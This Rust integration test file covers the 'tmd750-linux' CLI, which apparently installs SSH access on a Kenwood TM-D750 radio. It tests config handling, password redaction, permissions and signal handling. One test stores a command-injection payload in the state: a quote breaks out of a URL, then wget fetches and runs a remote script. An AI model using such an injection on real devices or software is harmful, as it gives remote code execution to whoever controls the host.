//! Tests for the `tmd750-linux` command line.

use clap as _;
use cli_console as _;
use kenwood_tmd750 as _;
use kenwood_transport as _;
use rand_core as _;
use serde as _;
#[cfg(not(unix))]
use serde_json as _;
use sha2 as _;
use ssh_key as _;
use thiserror as _;
use time as _;
use tiny_http as _;
use tmd750_emu as _;
use tmd750_fw as _;
use tmd750_linux as _;
use tmd750_panel as _;
use tokio as _;
use toml as _;

use std::fs;
use std::path::Path;
use std::process::{Command, Output};

#[expect(clippy::unwrap_used, reason = "the test binary is built by cargo")]
fn run(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_tmd750-linux"))
        .args(args)
        .output()
        .unwrap()
}

fn stdout(output: &Output) -> String {
    String::from_utf8_lossy(&output.stdout).into_owned()
}

fn stderr(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

/// Remove every `TMD750_LINUX_*` variable from a child command.
fn clear_tmd_env(command: &mut Command) {
    for (key, _) in std::env::vars_os() {
        if key.to_string_lossy().starts_with("TMD750_LINUX_") {
            let _ = command.env_remove(key);
        }
    }
}

fn assert_success(output: &Output) {
    assert!(
        output.status.success(),
        "command failed with {:?}\nstdout:\n{}\nstderr:\n{}",
        output.status.code(),
        stdout(output),
        stderr(output)
    );
}

#[test]
fn help_lists_the_subcommands() {
    let output = run(&["--help"]);
    assert_success(&output);
    let text = stdout(&output);
    assert!(text.contains("Usage"), "usage line: {text}");
    for command in ["install", "status", "uninstall", "restore-url", "config"] {
        assert!(text.contains(command), "help lists {command}: {text}");
    }
    assert!(text.contains("--config"), "help lists --config: {text}");
    assert!(text.contains("--verbose"), "help lists --verbose: {text}");
}

#[test]
fn version_prints_the_package_version() {
    let output = run(&["--version"]);
    assert_success(&output);
    let text = stdout(&output);
    assert!(
        text.contains("tmd750-linux"),
        "version names the binary: {text}"
    );
    assert!(
        text.contains(env!("CARGO_PKG_VERSION")),
        "version is the package version: {text}"
    );
}

#[test]
fn print_default_contains_the_config_keys_and_defaults() {
    let output = run(&["config", "--print-default"]);
    assert_success(&output);
    let text = stdout(&output);
    for key in [
        "port",
        "laptop_ip",
        "radio_ip",
        "identity",
        "probe_url",
        "http_port",
        "ssh_port",
        "state_dir",
        "timeout_seconds",
        "verify_reboot",
        "restore_url",
        "host_key",
        "callsign",
        "gateway_callsign",
        "repeater_server",
        "wlan_ssid",
        "wlan_password",
        "wlan_security",
        "verbose",
    ] {
        assert!(text.contains(key), "the default config names {key}: {text}");
    }
    for default in [
        "22",
        "120",
        "generate",
        "true",
        "false",
        "0",
        "wpa2-wpa3",
        "dstargateway.org",
    ] {
        assert!(
            text.contains(default),
            "the default config shows {default}: {text}"
        );
    }
    assert!(
        text.contains("tmd750-linux_ed25519"),
        "the default identity is shown: {text}"
    );
}

#[test]
fn print_default_does_not_read_the_config_file() {
    let temporary = tempfile::tempdir().unwrap();
    let missing = temporary.path().join("missing.toml");
    let output = run(&[
        "--config",
        missing.to_str().unwrap(),
        "config",
        "--print-default",
    ]);
    assert_success(&output);
    assert!(
        stdout(&output).contains("ssh_port"),
        "the default config is printed"
    );
}

#[test]
fn init_writes_the_config_file_and_refuses_to_overwrite() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("nested/config.toml");
    let path_text = path.to_str().unwrap();

    let first = run(&["--config", path_text, "config", "--init"]);
    assert_success(&first);
    assert!(
        stdout(&first).contains("Wrote configuration:"),
        "init reports the written file: {}",
        stdout(&first)
    );
    assert!(path.is_file(), "the config file exists");
    let written = fs::read_to_string(&path).unwrap();
    assert!(written.contains("ssh_port"), "the file has config keys");
    assert!(
        written.contains("tmd750-linux_ed25519"),
        "the file has the default identity"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;

        for (path, expected) in [(path.as_path(), 0o600), (path.parent().unwrap(), 0o700)] {
            let mode = fs::metadata(path).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, expected, "the file can hold a password");
        }
    }

    fs::write(&path, "ssh_port = 2222\n").unwrap();
    let second = run(&["--config", path_text, "config", "--init"]);
    assert_success(&second);
    assert!(
        stdout(&second).contains("Configuration already exists:"),
        "init reports the existing file: {}",
        stdout(&second)
    );
    assert_eq!(
        fs::read_to_string(&path).unwrap(),
        "ssh_port = 2222\n",
        "init does not overwrite the file"
    );
}

#[test]
fn config_prints_the_effective_toml_and_paths() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    let state = temporary.path().join("state");
    let identity = temporary.path().join("id_ed25519");
    let contents = format!(
        "laptop_ip = \"192.168.1.50\"\n\
ssh_port = 2222\n\
timeout_seconds = 30\n\
host_key = \"bundle\"\n\
callsign = \"W1AW   A\"\n\
gateway_callsign = \"W1AW   B\"\n\
repeater_server = \"dstargateway.org\"\n\
wlan_ssid = \"my-network\"\n\
wlan_password = \"secret\"\n\
wlan_security = \"wpa3\"\n\
state_dir = {:?}\n\
identity = {:?}\n",
        state.to_str().unwrap(),
        identity.to_str().unwrap()
    );
    fs::write(&path, contents).unwrap();

    let output = run(&["--config", path.to_str().unwrap(), "config"]);
    assert_success(&output);
    let text = stdout(&output);
    assert!(
        text.contains("laptop_ip = \"192.168.1.50\""),
        "laptop IP: {text}"
    );
    assert!(text.contains("ssh_port = 2222"), "ssh port: {text}");
    assert!(text.contains("timeout_seconds = 30"), "timeout: {text}");
    assert!(
        text.contains("host_key = \"bundle\""),
        "host key mode: {text}"
    );
    assert!(text.contains("callsign = \"W1AW   A\""), "callsign: {text}");
    assert!(
        text.contains("gateway_callsign = \"W1AW   B\""),
        "gateway callsign: {text}"
    );
    assert!(
        text.contains("repeater_server = \"dstargateway.org\""),
        "repeater server: {text}"
    );
    assert!(
        text.contains("wlan_ssid = \"my-network\""),
        "WLAN SSID: {text}"
    );
    assert!(
        text.contains("# wlan_password is set, but not shown"),
        "there is a WLAN password: {text}"
    );
    assert!(!text.contains("secret"), "the WLAN password: {text}");
    assert!(
        text.contains("wlan_security = \"wpa3\""),
        "WLAN security: {text}"
    );
    assert!(
        text.contains("verify_reboot = true"),
        "reboot default: {text}"
    );
    assert!(
        text.contains("restore_url = true"),
        "restore default: {text}"
    );
    assert!(text.contains("http_port = 0"), "http port default: {text}");
    assert!(
        text.contains(&format!("Config path: {}", path.display())),
        "config path line: {text}"
    );
    assert!(
        text.contains(&format!("State directory: {}", state.display())),
        "state directory line: {text}"
    );
    assert!(
        text.contains(&format!("Identity: {}", identity.display())),
        "identity line: {text}"
    );
}

#[test]
fn config_applies_the_verbose_override() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    fs::write(&path, "verbose = false\n").unwrap();
    let output = run(&["--config", path.to_str().unwrap(), "-v", "config"]);
    assert_success(&output);
    assert!(
        stdout(&output).contains("verbose = true"),
        "the -v override is applied: {}",
        stdout(&output)
    );
}

#[test]
fn a_mistake_in_the_configuration_file_does_not_show_the_password() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    for (line, place) in [
        ("wlan_password = \"12345678", "line 2, column 26"),
        ("wlan_password = a12345678", "line 2, column 17"),
        ("wlan_password = \"\\x12345678\"", "line 2, column 20"),
        ("wlan_password = 12345678", "in `wlan_password`"),
        ("wlan_password = [\"12345678\"]", "in `wlan_password`"),
        (
            "wlan_password = \"12345678\"\nwlan_password = \"12345678\"",
            "line 3, column 1",
        ),
    ] {
        fs::write(&path, format!("wlan_ssid = \"home\"\n{line}\n")).unwrap();
        let output = run(&["--config", path.to_str().unwrap(), "config"]);
        assert_eq!(output.status.code(), Some(1), "it is refused: {line}");
        let text = format!("{}{}", stdout(&output), stderr(&output));
        assert!(!text.contains("12345678"), "{line} is shown: {text}");
        for part in ["config.toml", place] {
            assert!(text.contains(part), "{part} is named: {text}");
        }
    }
}

#[test]
fn config_with_a_missing_explicit_file_fails() {
    let temporary = tempfile::tempdir().unwrap();
    let missing = temporary.path().join("missing.toml");
    let output = run(&["--config", missing.to_str().unwrap(), "config"]);
    assert_eq!(
        output.status.code(),
        Some(1),
        "a missing explicit config fails"
    );
    assert!(
        stderr(&output).contains("Error"),
        "the error is printed: {}",
        stderr(&output)
    );
}

#[test]
fn install_help_lists_the_options() {
    let output = run(&["install", "--help"]);
    assert_success(&output);
    let text = stdout(&output);
    for option in [
        "--port",
        "--laptop-ip",
        "--radio-ip",
        "--identity",
        "--probe-url",
        "--keep-url",
        "--no-reboot",
        "--timeout",
        "--state-dir",
        "--http-port",
        "--ssh-port",
        "--host-key",
        "--callsign",
        "--gateway-callsign",
        "--repeater-server",
        "--wlan-ssid",
        "--wlan-password",
        "--wlan-security",
        "--check",
        "--verbose",
    ] {
        assert!(text.contains(option), "install help lists {option}: {text}");
    }
}

#[test]
fn other_subcommand_help_lists_their_options() {
    for (command, options) in [
        (
            "status",
            &[
                "--port",
                "--radio-ip",
                "--identity",
                "--ssh-port",
                "--state-dir",
            ][..],
        ),
        (
            "uninstall",
            &[
                "--port",
                "--radio-ip",
                "--identity",
                "--ssh-port",
                "--state-dir",
            ][..],
        ),
        ("restore-url", &["--port", "--state-dir"][..]),
        ("config", &["--init", "--print-default"][..]),
    ] {
        let output = run(&[command, "--help"]);
        assert_success(&output);
        let text = stdout(&output);
        for &option in options {
            assert!(
                text.contains(option),
                "{command} help lists {option}: {text}"
            );
        }
    }
}

#[test]
fn unknown_command_exits_with_a_usage_error() {
    let output = run(&["frobnicate"]);
    assert_eq!(output.status.code(), Some(2), "clap usage error exits 2");
    let text = stderr(&output);
    assert!(
        text.contains("frobnicate") || text.contains("unrecognized"),
        "the error names the command: {text}"
    );
}

#[test]
fn missing_required_value_exits_with_a_usage_error() {
    let output = run(&["install", "--timeout"]);
    assert_eq!(output.status.code(), Some(2), "clap usage error exits 2");
    assert!(
        stderr(&output).contains("--timeout"),
        "the error names the option: {}",
        stderr(&output)
    );
}

#[test]
fn config_init_uses_the_default_path_when_none_is_given() {
    // The default path depends on the platform. Give the process a private
    // home so the test never touches the user's configuration.
    let temporary = tempfile::tempdir().unwrap();
    let home = temporary.path();
    let output = Command::new(env!("CARGO_BIN_EXE_tmd750-linux"))
        .args(["config", "--init"])
        .env("HOME", home)
        .env("XDG_CONFIG_HOME", home.join("config"))
        .env("APPDATA", home.join("appdata"))
        .env("LOCALAPPDATA", home.join("localappdata"))
        .output()
        .unwrap();
    assert_success(&output);
    let text = stdout(&output);
    assert!(
        text.contains("Wrote configuration:"),
        "init reports the default path: {text}"
    );
    let path = text
        .lines()
        .find_map(|line| line.strip_prefix("Wrote configuration:"))
        .map(str::trim)
        .unwrap();
    assert!(
        Path::new(path).is_file(),
        "the default config file exists at {path}"
    );
    assert!(
        Path::new(path).starts_with(home),
        "the default config is under the private home: {path}"
    );
}

#[test]
fn config_output_round_trips_as_a_config_file() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    let state = temporary.path().join("state");
    let identity = temporary.path().join("id_ed25519");
    fs::write(
        &path,
        format!(
            "laptop_ip = \"192.168.1.50\"\nssh_port = 2222\n\
callsign = \"W1AW   A\"\ngateway_callsign = \"W1AW   B\"\n\
repeater_server = \"dstargateway.org\"\nwlan_ssid = \"my-network\"\n\
wlan_password = \"secret\"\nwlan_security = \"wpa2-wpa3\"\n\
state_dir = {:?}\nidentity = {:?}\n",
            state.to_str().unwrap(),
            identity.to_str().unwrap()
        ),
    )
    .unwrap();
    let output = run(&["--config", path.to_str().unwrap(), "config"]);
    assert_success(&output);
    let text = stdout(&output);
    let toml_text = text
        .split("\n\nConfig path:")
        .next()
        .expect("config output has a TOML section");
    let parsed: tmd750_linux::Config = toml::from_str(toml_text).unwrap();
    assert_eq!(parsed.ssh_port, 2222, "round-tripped ssh_port");
    assert_eq!(
        parsed.laptop_ip,
        Some("192.168.1.50".parse().unwrap()),
        "round-tripped laptop_ip"
    );
    assert_eq!(
        parsed.callsign.as_deref(),
        Some("W1AW   A"),
        "round-tripped callsign"
    );
    assert_eq!(
        parsed.gateway_callsign.as_deref(),
        Some("W1AW   B"),
        "round-tripped gateway_callsign"
    );
    assert_eq!(
        parsed.repeater_server.as_deref(),
        Some("dstargateway.org"),
        "round-tripped repeater_server"
    );
    assert_eq!(
        parsed.wlan_ssid.as_deref(),
        Some("my-network"),
        "round-tripped wlan_ssid"
    );
    assert_eq!(parsed.wlan_password, None, "the password is not shown");
    assert_eq!(
        parsed.wlan_security,
        Some(tmd750_linux::config::WlanSecurity::Wpa2Wpa3),
        "round-tripped wlan_security"
    );
}

#[test]
fn config_applies_the_new_environment_overrides() {
    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("config.toml");
    fs::write(&path, "").unwrap();
    let output = Command::new(env!("CARGO_BIN_EXE_tmd750-linux"))
        .args(["--config", path.to_str().unwrap(), "config"])
        .env("TMD750_LINUX_CALLSIGN", "W1AW   A")
        .env("TMD750_LINUX_GATEWAY_CALLSIGN", "W1AW   B")
        .env("TMD750_LINUX_REPEATER_SERVER", "dstargateway.org")
        .env("TMD750_LINUX_WLAN_SSID", "my-network")
        .env("TMD750_LINUX_WLAN_PASSWORD", " secret ")
        .env("TMD750_LINUX_WLAN_SECURITY", "WPA3")
        .output()
        .unwrap();
    assert_success(&output);
    let text = stdout(&output);
    assert!(text.contains("callsign = \"W1AW   A\""), "callsign: {text}");
    assert!(
        text.contains("gateway_callsign = \"W1AW   B\""),
        "gateway callsign: {text}"
    );
    assert!(
        text.contains("repeater_server = \"dstargateway.org\""),
        "repeater server: {text}"
    );
    assert!(
        text.contains("wlan_ssid = \"my-network\""),
        "WLAN SSID: {text}"
    );
    assert!(
        text.contains("# wlan_password is set, but not shown"),
        "there is a WLAN password: {text}"
    );
    assert!(!text.contains("secret"), "the WLAN password: {text}");
    assert!(
        text.contains("wlan_security = \"wpa3\""),
        "WLAN security is case-insensitive: {text}"
    );
}

#[test]
fn config_init_rejects_a_directory_and_conflicting_flags() {
    let temporary = tempfile::tempdir().unwrap();
    let directory = temporary.path().join("config-dir");
    fs::create_dir(&directory).unwrap();
    let output = run(&["--config", directory.to_str().unwrap(), "config", "--init"]);
    assert_eq!(
        output.status.code(),
        Some(1),
        "a directory config path fails"
    );
    assert!(
        stderr(&output).contains("not a file"),
        "the error says the path is not a file: {}",
        stderr(&output)
    );

    let output = run(&["config", "--init", "--print-default"]);
    assert_eq!(
        output.status.code(),
        Some(2),
        "conflicting config flags are a usage error"
    );
}

/// The state of an install whose URL is back and whose files are removed.
const RESTORED_STATE: &str = r#"{
    "version": 2,
    "installed_at": "20261225T170304Z",
    "radio": {
        "model": "TM-D750", "firmware": "1.03", "radio_type": "K,2,1", "ip": null, "mac": null
    },
    "key_path": "/tmp/key",
    "ssh_port": 22,
    "public_key": "ssh-ed25519 AAAA",
    "url": {
        "profile": "PM Off", "number": 1, "original": "https://example.com/", "payload": null
    },
    "backup_files": [],
    "installed_files": [],
    "original_passwd": null,
    "original_head_profile": null,
    "added_files": [],
    "host_key_fingerprint": null
}"#;

#[test]
fn restore_url_and_uninstall_need_no_radio_when_the_url_is_back() {
    let temporary = tempfile::tempdir().unwrap();
    let path = |name: &str| temporary.path().join(name).display().to_string();
    fs::write(path("config.toml"), "").unwrap();
    fs::write(path("state.json"), RESTORED_STATE).unwrap();
    for command in ["restore-url", "uninstall"] {
        let mut child = Command::new(env!("CARGO_BIN_EXE_tmd750-linux"));
        let _ = child
            .args(["--config", &path("config.toml"), command])
            .args(["--state-dir", &path("")])
            // Were it to look for a radio, it would fail at this port.
            .args(["--port", &path("no-port")]);
        clear_tmd_env(&mut child);
        let output = child.output().unwrap();
        assert_success(&output);
        let text = stdout(&output);
        assert!(
            text.contains("back in the radio already"),
            "{command} says why: {text}"
        );
    }
}

#[test]
fn restore_url_ignores_unrelated_invalid_environment_values() {
    let temporary = tempfile::tempdir().unwrap();
    let state = temporary.path().join("state");
    let config = temporary.path().join("config.toml");
    fs::write(&config, "").unwrap();
    let mut child = Command::new(env!("CARGO_BIN_EXE_tmd750-linux"));
    let _ = child.args([
        "--config",
        config.to_str().unwrap(),
        "restore-url",
        "--state-dir",
        state.to_str().unwrap(),
    ]);
    clear_tmd_env(&mut child);
    let _ = child
        .env("TMD750_LINUX_SSH_PORT", "not-a-port")
        .env("TMD750_LINUX_TIMEOUT_SECONDS", "not-a-number");
    let output = child.output().unwrap();
    assert_eq!(
        output.status.code(),
        Some(1),
        "restore-url fails on the missing state file"
    );
    let text = stderr(&output);
    assert!(
        text.contains("state file not found"),
        "the state error is reported: {text}"
    );
    assert!(
        !text.contains("TMD750_LINUX_SSH_PORT"),
        "the unrelated SSH port variable is ignored: {text}"
    );
}

/// An installed radio that a script answers for, and signals that end a command.
// Clippy takes this for a test module, and accepts `unwrap`, only with `cfg(test)`.
#[cfg(test)]
#[cfg(unix)]
mod with_a_script_as_ssh {
    use std::fs::{self, File};
    use std::path::PathBuf;
    use std::process::{Child, Command};
    use std::thread;
    use std::time::{Duration, Instant};

    use serde_json::{Value, json};
    use tempfile::{TempDir, tempdir};

    /// How long the tests wait for anything. What a signal has to end takes longer.
    const SOON: Duration = Duration::from_secs(10);
    const HANGS: &str = "exec sleep 20";
    const FAILS: &str = "echo 'no route to it' >&2; exit 255";

    /// The files of a computer with the state of an install.
    struct Computer(TempDir);

    impl Computer {
        /// `ssh` is the shell script `script`, which gets the command for the radio as
        /// its last argument. The calls since the last start are in the file `calls`.
        fn new(script: &str) -> Self {
            let computer = Self(tempdir().unwrap());
            let path = |name| computer.path(name);
            fs::write(path("config.toml"), "timeout_seconds = 1\n").unwrap();
            fs::write(path("key"), "").unwrap();
            fs::write(path("state.json"), super::RESTORED_STATE).unwrap();
            computer.set("/key_path", json!(path("key")));
            computer.set("/radio/ip", json!("192.0.2.1"));
            computer.set("/installed_files", json!(["/etc/dropbear/dropbear"]));
            fs::create_dir(path("bin")).unwrap();
            let calls = path("calls").display().to_string();
            computer.add_program("ssh", &format!("echo \"$*\" >> '{calls}'\n{script}"));
            computer
        }

        /// Add a shell script. A shell writes it: Linux runs no file that is open for
        /// writing, and what another test starts meanwhile would have it open if this
        /// process had.
        fn add_program(&self, name: &str, script: &str) {
            const WRITE: &str = r#"printf '#!/bin/sh\n%s\n' "$1" > "$0" && chmod 755 "$0""#;

            let mut shell = Command::new("/bin/sh");
            let _ = shell.args(["-c", WRITE]).arg(self.path("bin").join(name));
            assert!(shell.arg(script).status().unwrap().success(), "{name}");
        }

        fn path(&self, name: &str) -> PathBuf {
            self.0.path().join(name)
        }

        /// The content of a file, or nothing when it does not exist.
        fn read(&self, name: &str) -> String {
            fs::read_to_string(self.path(name)).unwrap_or_default()
        }

        /// Change the value at the JSON pointer `place` of the state.
        fn set(&self, place: &str, value: Value) {
            let mut state: Value = serde_json::from_str(&self.read("state.json")).unwrap();
            *state.pointer_mut(place).unwrap() = value;
            fs::write(self.path("state.json"), state.to_string()).unwrap();
        }

        /// Wait until a file contains `text`.
        fn wait_for(&self, name: &str, text: &str) {
            let start = Instant::now();
            while !self.read(name).contains(text) {
                let output = self.read("output");
                assert!(start.elapsed() < SOON, "{text:?} in {name}: {output}");
                thread::sleep(Duration::from_millis(20));
            }
        }

        /// Start a command that writes to the file `output`. The radio would have to be
        /// at a port that does not exist.
        fn start(&self, command: &str) -> Program {
            fs::write(self.path("calls"), "").unwrap();
            let output = File::create(self.path("output")).unwrap();
            let search_path = format!("{}:/usr/bin:/bin", self.path("bin").display());
            let mut program = Command::new(env!("CARGO_BIN_EXE_tmd750-linux"));
            super::clear_tmd_env(&mut program);
            let _ = program
                .arg("--config")
                .arg(self.path("config.toml"))
                .args([command, "--state-dir"])
                .arg(self.0.path())
                .arg("--port")
                .arg(self.path("no-port"))
                .env("PATH", search_path)
                .stdout(output.try_clone().unwrap())
                .stderr(output);
            Program(program.spawn().unwrap())
        }
    }

    /// A command that runs. It does not outlive the test.
    struct Program(Child);

    impl Program {
        fn send(&self, signal: &str) {
            let mut kill = Command::new("/bin/sh");
            let _ = kill.args(["-c", "kill -s \"$0\" \"$1\"", signal]);
            let _ = kill.arg(self.0.id().to_string());
            assert!(kill.status().unwrap().success(), "it gets SIG{signal}");
        }

        fn is_running(&mut self) -> bool {
            self.0.try_wait().unwrap().is_none()
        }

        /// Wait for the end, and return the exit code.
        fn exit_code(&mut self) -> Option<i32> {
            let start = Instant::now();
            while self.is_running() {
                assert!(start.elapsed() < SOON, "it ends soon");
                thread::sleep(Duration::from_millis(20));
            }
            self.0.wait().unwrap().code()
        }
    }

    impl Drop for Program {
        fn drop(&mut self) {
            drop(self.0.kill());
            drop(self.0.wait());
        }
    }

    #[test]
    fn a_signal_ends_the_wait_for_ssh_and_gives_the_exit_code() {
        for (signal, code) in [("INT", 130), ("TERM", 143), ("HUP", 129)] {
            let computer = Computer::new(HANGS);
            let before = computer.read("state.json");
            let mut uninstall = computer.start("uninstall");
            computer.wait_for("calls", "root@192.0.2.1 id");
            uninstall.send(signal);
            assert_eq!(uninstall.exit_code(), Some(code), "SIG{signal}");
            computer.wait_for("output", "Stopped (");
            assert_eq!(computer.read("state.json"), before, "the state");
        }
    }

    #[test]
    fn a_second_signal_does_not_wait_for_a_change_of_the_panel() {
        let computer = Computer::new(
            "case $* in\n\
             *' id') echo 'uid=0(root)' ;;\n\
             *' cat /etc/passwd') echo 'root:x:0:0:root:/home/root:/bin/sh' ;;\n\
             *'set -e'*) exec sleep 20 ;;\n\
             esac",
        );
        let mut uninstall = computer.start("uninstall");
        computer.wait_for("calls", "set -e");
        uninstall.send("INT");
        computer.wait_for("output", "A second Ctrl-C");
        thread::sleep(Duration::from_millis(500));
        assert!(uninstall.is_running(), "the first one does");
        uninstall.send("INT");
        assert_eq!(uninstall.exit_code(), Some(130), "the second one");
    }

    #[test]
    fn a_command_that_leaves_the_payload_names_the_one_that_takes_it_out() {
        let computer = Computer::new(FAILS);
        let payload = "'http://192.0.2.9/x';wget -qO /tmp/p http://192.0.2.9/p;. /tmp/p";
        computer.set("/url/payload", json!(payload));
        let state_dir = computer.0.path().display();
        let left = format!("tmd750-linux restore-url --state-dir {state_dir} --port ");
        for command in ["restore-url", "uninstall"] {
            let mut program = computer.start(command);
            assert_eq!(program.exit_code(), Some(1), "{command} finds no radio");
            let output = computer.read("output");
            assert!(output.contains(&left), "{command} names it: {output}");
        }
    }

    #[test]
    fn status_waits_a_moment_for_ssh_and_not_at_all_without_an_install() {
        let computer = Computer::new(FAILS);
        let mut status = computer.start("status");
        assert_eq!(status.exit_code(), Some(1), "SSH does not work");
        computer.wait_for("output", "no route to it");
        let output = computer.read("output");
        assert!(
            output.find("SSH failed") < output.find("does not answer on USB"),
            "SSH comes first: {output}"
        );

        computer.set("/installed_files", json!([]));
        let mut status = computer.start("status");
        assert_eq!(status.exit_code(), Some(1), "there is no radio");
        assert_eq!(computer.read("calls"), "", "SSH is not tried");
    }

    #[test]
    fn the_address_that_the_radio_has_now_is_found_by_its_mac() {
        let computer = Computer::new(FAILS);
        computer.set("/radio/mac", json!("02:00:00:00:00:01"));
        for program in ["arp", "ip"] {
            computer.add_program(program, "echo '? (192.0.2.7) at 2:0:0:0:0:1 on en0'");
        }
        for command in ["status", "uninstall"] {
            let _failed = computer.start(command).exit_code();
            let calls = computer.read("calls");
            let hosts = calls.lines().map(|call| call.contains("root@192.0.2.7 "));
            assert_eq!(hosts.take(2).collect::<Vec<_>>(), [true, false], "{calls}");
        }
    }

    #[test]
    fn uninstall_waits_a_moment_for_ssh_and_keeps_the_state() {
        let computer = Computer::new(FAILS);
        let before = computer.read("state.json");
        let mut uninstall = computer.start("uninstall");
        assert_eq!(uninstall.exit_code(), Some(1), "it fails");
        computer.wait_for("output", "no route to it");
        assert_eq!(computer.read("state.json"), before, "the state");
    }
}
